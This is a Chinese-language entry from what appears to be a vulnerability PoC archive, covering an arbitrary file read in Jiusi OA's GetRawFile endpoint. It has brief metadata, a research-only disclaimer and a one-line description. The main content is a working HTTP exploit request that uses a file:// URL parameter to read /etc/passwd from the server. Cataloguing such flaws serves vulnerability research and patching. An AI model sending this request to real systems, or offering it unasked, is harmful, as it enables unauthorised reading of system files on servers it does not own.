---
title: 九思OA GetRawFile-任意文件读取
cve: ''
severity: 低危
type: 任意文件读取
vendor: 九思
product: 九思OA
published: '2021-01-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-1164.html
biupoc_url: https://poc.biu.life/ti/mcc5rc7xG1IrY_Bp8AydW0V9glwyDdfVzQcBv1CKDQ371Oa_SVDdAHvXcME-1d6YRYG3C_4Zj2sh8tj_GRaE0gc
references:
- https://www.ddpoc.com/DVB-2021-1164.html
---

# 九思OA GetRawFile-任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mcc5rc7xG1IrY_Bp8AydW0V9glwyDdfVzQcBv1CKDQ371Oa_SVDdAHvXcME-1d6YRYG3C_4Zj2sh8tj_GRaE0gc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **漏洞类型**：任意文件读取
- **影响产品**：九思OA
- **收录日期**：2021-01-19
- **PoC 状态**：Public

## 描述

【漏洞对象】九思OA 【涉及版本】GetRawFile 【漏洞描述】 九思OA任意文件读取

## PoC

```http
GET /jsoa/GetRawFile?url=file:///etc/passwd HTTP/1.1
Host: 
Accept: */*
```

独立文件：[`pocs/2021/2021_九思oa-getrawfile-任意文件读取.http`](../../pocs/2021/2021_九思oa-getrawfile-任意文件读取.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-1164.html
